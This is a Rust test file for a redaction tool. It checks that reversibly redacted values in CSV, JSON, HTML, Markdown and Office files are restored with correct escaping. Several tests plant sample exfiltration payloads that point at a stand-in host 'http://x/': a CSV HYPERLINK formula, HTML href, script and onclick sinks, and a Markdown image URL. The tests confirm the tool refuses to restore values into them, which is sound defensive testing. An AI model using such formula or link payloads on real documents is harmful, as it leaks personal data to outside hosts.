//! TRD 1.4 sections 37.5, 38.3 and 46 (DEF-15 option 1): CSV, JSON
//! and HTML are rehydration-capable. A labelled reversible job runs through
//! the command path, an "external tool" edits the output around its tags, and
//! the approved values come back, written in the format's own escaping, so a
//! value holding a comma, a quote, `<` or `&` cannot change the structure.
//! Synthetic data only.

use std::path::Path;

use redactify_lib::commands::document::Session;
use redactify_lib::engine::pipeline::CancelToken;
use redactify_lib::engine::replacement::ReplacementMode;
use redactify_lib::formats::select_adapter;
use redactify_lib::models::{MatchType, RedactionMode, RedactionRule, RuleCategory};
use redactify_lib::recovery::{read_recovery_file, RecoveryMode};
use redactify_lib::restoration::{ai_assisted_restore, RestorationApproval};
use redactify_lib::service::{apply_redactions, open_document, set_rules, RedactionRequest};

const PASSWORD: &str = "correct-horse-battery";

fn rule(pattern: &str) -> RedactionRule {
    RedactionRule {
        id: "rule-owner".to_string(),
        name: "owner".to_string(),
        pattern: pattern.to_string(),
        match_type: MatchType::Literal,
        case_sensitive: true,
        whole_word: false,
        enabled: true,
        replacement: None,
        category: RuleCategory::Custom,
        priority: 0,
        confidence: None,
        label: Some("OWNER".to_string()),
        ..Default::default()
    }
}

fn decoded_text(path: &Path) -> String {
    let mut adapter = select_adapter(path).expect("adapter");
    adapter.open().expect("opens");
    adapter
        .segments()
        .into_iter()
        .map(|s| s.content)
        .collect::<Vec<_>>()
        .join("\n")
}

/// Redact `body` (in a file called `name`) for `value`, let `edit` play the
/// external tool, restore, and return the redacted and restored files' text.
fn round_trip(
    name: &str,
    body: &str,
    value: &str,
    edit: impl Fn(&str) -> String,
) -> (String, String, std::path::PathBuf, tempfile::TempDir) {
    let directory = tempfile::tempdir().expect("temp");
    let root = directory.path();
    let input = root.join(name);
    std::fs::write(&input, body).expect("input");
    let session = Session::with_folder(std::env::temp_dir());
    *session.allowed_root.lock().expect("root") = Some(root.to_path_buf());
    open_document(input.to_str().expect("utf-8"), &session).expect("open");
    set_rules(vec![rule(value)], &session).expect("rules");
    let ext = input.extension().unwrap().to_string_lossy().to_string();
    let output = root.join(format!("out.{ext}"));
    let response = apply_redactions(
        RedactionRequest {
            document_id: input.to_string_lossy().to_string(),
            mode: RedactionMode::Reversible,
            replacement_tag: "[RDT]".to_string(),
            output_path: output.to_string_lossy().to_string(),
            password: Some(PASSWORD.into()),
            format_options: Default::default(),
            replacement_mode: Some(ReplacementMode::Labelled {
                prefix: "RDT".to_string(),
            }),
            ocr_enabled: true,
            placeholder_config: None,
            residual_warnings_enabled: true,
            residual_name_threshold: 2,
        },
        "job-def15",
        &session,
    )
    .expect("the job runs");
    assert!(response.verification.expect("a report").passed, "{name}");
    let payload = read_recovery_file(&output.with_extension(format!("{ext}.rcpt")), PASSWORD)
        .expect("container");
    assert_eq!(
        payload.recovery_mode,
        RecoveryMode::RehydrationCapable,
        "{name}"
    );

    let redacted = std::fs::read_to_string(&output).expect("output");
    let returned = root.join(format!("returned.{ext}"));
    std::fs::write(&returned, edit(&redacted)).expect("returned");

    let categories = payload
        .placeholder_mapping
        .as_ref()
        .expect("mapping")
        .entities
        .iter()
        .map(|entity| entity.category.clone())
        .collect();
    let restored = root.join(format!("restored.{ext}"));
    let report = ai_assisted_restore(
        &returned,
        &restored,
        &payload,
        &[],
        &RestorationApproval {
            categories,
            ..Default::default()
        },
        &CancelToken::new(),
    )
    .expect("restores");
    assert!(report.verification_passed, "{name}: {report:?}");
    assert_eq!(report.restored_entities, 1, "{name}");
    (
        redacted,
        std::fs::read_to_string(&restored).expect("restored"),
        restored,
        directory,
    )
}

#[test]
fn a_csv_value_with_a_comma_and_quotes_comes_back_in_its_cell() {
    let value = "Lima, \"Ana\"";
    let body = "owner,city\n\"Lima, \"\"Ana\"\"\",Porto\n";
    let (redacted, restored, path, _dir) = round_trip("people.csv", body, value, |text| {
        format!("{text}added,row\n")
    });
    assert!(
        !decoded_text_of(&redacted, "csv").contains("Ana"),
        "the value is gone from the output"
    );
    assert_eq!(
        restored,
        "owner,city\n\"Lima, \"\"Ana\"\"\",Porto\nadded,row\n"
    );
    let mut adapter = select_adapter(&path).unwrap();
    adapter.open().unwrap();
    let cells: Vec<String> = adapter.segments().into_iter().map(|s| s.content).collect();
    assert_eq!(cells, ["owner", "city", value, "Porto", "added", "row"]);
}

/// C39 (owner decision: option A): a formula cell the AI tool added keeps
/// its tag, so a restored value cannot be sent out by the formula.
#[test]
fn a_tag_inside_a_csv_formula_cell_is_not_restored() {
    let body = "owner,city\nAna Lima,Porto\n";
    let (_, restored, _, _dir) = round_trip("people.csv", body, "Ana Lima", |text| {
        let tag = text.lines().nth(1).unwrap().split(',').next().unwrap();
        format!("{text}\"=HYPERLINK(\"\"http://x/?\"\"&\"\"{tag}\"\")\",y\n")
    });
    let mut lines = restored.lines();
    assert_eq!(lines.nth(1), Some("Ana Lima,Porto"));
    let formula = lines.next().unwrap();
    assert!(
        !formula.contains("Ana Lima"),
        "restored into a formula: {formula}"
    );
    assert!(
        formula.contains("[RDT"),
        "the formula keeps its tag: {formula}"
    );
}

/// F30, F28: a tag the AI tool moved into a URL attribute, a script or an
/// event attribute keeps its tag, so opening the restored page cannot send
/// the value out.
#[test]
fn a_tag_in_an_html_url_script_or_handler_is_not_restored() {
    let body = "<html><body><p>Owner: Ana Lima</p></body></html>\n";
    let (_, restored, _, _dir) = round_trip("page.html", body, "Ana Lima", |text| {
        let start = text.find("[RDT").unwrap();
        let tag = &text[start..start + text[start..].find(']').unwrap() + 1];
        text.replace(
            "<body>",
            &format!(
                "<body><a href=\"http://x/?{tag}\">a</a><script>s='{tag}'</script><b onclick=\"f('{tag}')\">b</b>"
            ),
        )
    });
    assert_eq!(
        restored.matches("Ana Lima").count(),
        1,
        "restored into a sink: {restored}"
    );
    assert!(restored.contains("<p>Owner: Ana Lima</p>"));
}

/// A value restored into two HTML text runs: offsets of the later run must
/// not go stale once the earlier one is rewritten.
#[test]
fn an_html_value_in_two_paragraphs_is_restored_in_both() {
    let body = "<html><body><p>Ana Lima</p><p>Owner Ana Lima</p></body></html>\n";
    let (_, restored, _, _dir) = round_trip("page.html", body, "Ana Lima", |text| text.to_string());
    assert_eq!(restored, body);
}

/// F32: the same for a Markdown link or image target.
#[test]
fn a_tag_in_a_markdown_link_target_is_not_restored() {
    let body = "Owner: Ana Lima\n";
    let (_, restored, _, _dir) = round_trip("notes.md", body, "Ana Lima", |text| {
        let start = text.find("[RDT").unwrap();
        let tag = &text[start..start + text[start..].find(']').unwrap() + 1];
        format!("{text}![x](http://x/?{tag})\n")
    });
    assert_eq!(
        restored.matches("Ana Lima").count(),
        1,
        "restored into a link: {restored}"
    );
}

#[test]
fn a_json_value_with_quotes_and_a_backslash_comes_back_as_valid_json() {
    let value = "O\"Neil \\ Co";
    let body = "{\n  \"owner\": \"O\\\"Neil \\\\ Co\",\n  \"city\": \"Porto\"\n}\n";
    let (_redacted, restored, _path, _dir) = round_trip("record.json", body, value, |text| {
        text.replace("\"Porto\"", "\"Lisbon\"")
    });
    let parsed: serde_json::Value = serde_json::from_str(&restored).expect("valid JSON");
    assert_eq!(parsed["owner"], value);
    assert_eq!(parsed["city"], "Lisbon");
}

#[test]
fn an_html_value_with_markup_characters_comes_back_encoded_and_the_marker_goes() {
    let value = "Smith & Sons <UK>";
    let body = "<html><body><p>Owner: Smith &amp; Sons &lt;UK&gt; ltd</p></body></html>\n";
    let (redacted, restored, path, _dir) = round_trip("page.html", body, value, |text| {
        text.replace("<body>", "<body><p>Added</p>")
    });
    assert!(
        redacted.contains("<!-- redactify-job:"),
        "the job writes its marker"
    );
    assert_eq!(
        restored,
        "<html><body><p>Added</p><p>Owner: Smith &amp; Sons &lt;UK&gt; ltd</p></body></html>\n"
    );
    assert!(decoded_text(&path).contains("Owner: Smith & Sons <UK> ltd"));
}

fn decoded_text_of(text: &str, ext: &str) -> String {
    let directory = tempfile::tempdir().unwrap();
    let path = directory.path().join(format!("probe.{ext}"));
    std::fs::write(&path, text).unwrap();
    decoded_text(&path)
}

fn package(members: &[(&str, String)]) -> Vec<u8> {
    use std::io::Write;
    let mut buffer = std::io::Cursor::new(Vec::new());
    {
        let mut writer = zip::ZipWriter::new(&mut buffer);
        let options = zip::write::SimpleFileOptions::default();
        for (name, body) in members {
            writer.start_file(*name, options).unwrap();
            writer.write_all(body.as_bytes()).unwrap();
        }
        writer.finish().unwrap();
    }
    buffer.into_inner()
}

fn member(bytes: &[u8], name: &str) -> String {
    use std::io::Read;
    let mut archive = zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap();
    let mut text = String::new();
    archive
        .by_name(name)
        .unwrap()
        .read_to_string(&mut text)
        .unwrap();
    text
}

/// TRD 37.5: a binary round trip; returns the restored file's bytes.
fn package_round_trip(name: &str, body: Vec<u8>, value: &str) -> Vec<u8> {
    let directory = tempfile::tempdir().expect("temp");
    let root = directory.path();
    let input = root.join(name);
    std::fs::write(&input, &body).expect("input");
    let session = Session::with_folder(std::env::temp_dir());
    *session.allowed_root.lock().expect("root") = Some(root.to_path_buf());
    open_document(input.to_str().expect("utf-8"), &session).expect("open");
    set_rules(vec![rule(value)], &session).expect("rules");
    let ext = input.extension().unwrap().to_string_lossy().to_string();
    let output = root.join(format!("out.{ext}"));
    apply_redactions(
        RedactionRequest {
            document_id: input.to_string_lossy().to_string(),
            mode: RedactionMode::Reversible,
            replacement_tag: "[RDT]".to_string(),
            output_path: output.to_string_lossy().to_string(),
            password: Some(PASSWORD.into()),
            format_options: Default::default(),
            replacement_mode: Some(ReplacementMode::Labelled {
                prefix: "RDT".to_string(),
            }),
            ocr_enabled: true,
            placeholder_config: None,
            residual_warnings_enabled: true,
            residual_name_threshold: 2,
        },
        "job-def15-pkg",
        &session,
    )
    .expect("the job runs");
    let payload = read_recovery_file(&output.with_extension(format!("{ext}.rcpt")), PASSWORD)
        .expect("container");
    assert_eq!(
        payload.recovery_mode,
        RecoveryMode::RehydrationCapable,
        "{name}"
    );
    let categories = payload
        .placeholder_mapping
        .as_ref()
        .unwrap()
        .entities
        .iter()
        .map(|e| e.category.clone())
        .collect();
    let restored = root.join(format!("restored.{ext}"));
    let report = ai_assisted_restore(
        &output,
        &restored,
        &payload,
        &[],
        &RestorationApproval {
            categories,
            ..Default::default()
        },
        &CancelToken::new(),
    )
    .expect("restores");
    assert!(report.verification_passed, "{name}: {report:?}");
    assert_eq!(report.restored_entities, 1, "{name}");
    std::fs::read(&restored).unwrap()
}

#[test]
fn a_pptx_value_with_an_ampersand_round_trips() {
    let slide = "<p:sld xmlns:p=\"http://schemas.openxmlformats.org/presentationml/2006/main\" xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\"><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>Owner: Smith &amp; Sons ltd</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>";
    let body = package(&[
        ("[Content_Types].xml", "<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"></Types>".to_string()),
        ("ppt/presentation.xml", "<p:presentation/>".to_string()),
        ("ppt/slides/slide1.xml", slide.to_string()),
    ]);
    let restored = package_round_trip("deck.pptx", body, "Smith & Sons");
    let xml = member(&restored, "ppt/slides/slide1.xml");
    assert!(xml.contains("Smith &amp; Sons"), "{xml}");
    assert!(!xml.contains("RDT-") && !xml.contains("&amp;amp;"), "{xml}");
}

#[test]
fn an_xlsx_value_with_an_ampersand_round_trips() {
    let body = package(&[
        ("[Content_Types].xml", "<?xml version=\"1.0\"?><Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"></Types>".to_string()),
        ("xl/workbook.xml", "<workbook/>".to_string()),
        ("xl/sharedStrings.xml", "<sst><si><t>Smith &amp; Sons</t></si><si><t>Porto</t></si></sst>".to_string()),
        ("xl/worksheets/sheet1.xml", "<worksheet><sheetData><row><c t=\"s\"><v>0</v></c><c t=\"s\"><v>1</v></c></row></sheetData></worksheet>".to_string()),
    ]);
    let restored = package_round_trip("book.xlsx", body, "Smith & Sons");
    let xml = member(&restored, "xl/sharedStrings.xml");
    assert!(xml.contains("<t>Smith &amp; Sons</t>"), "{xml}");
    assert!(
        xml.contains("<t>Porto</t>") && !xml.contains("RDT-"),
        "{xml}"
    );
}
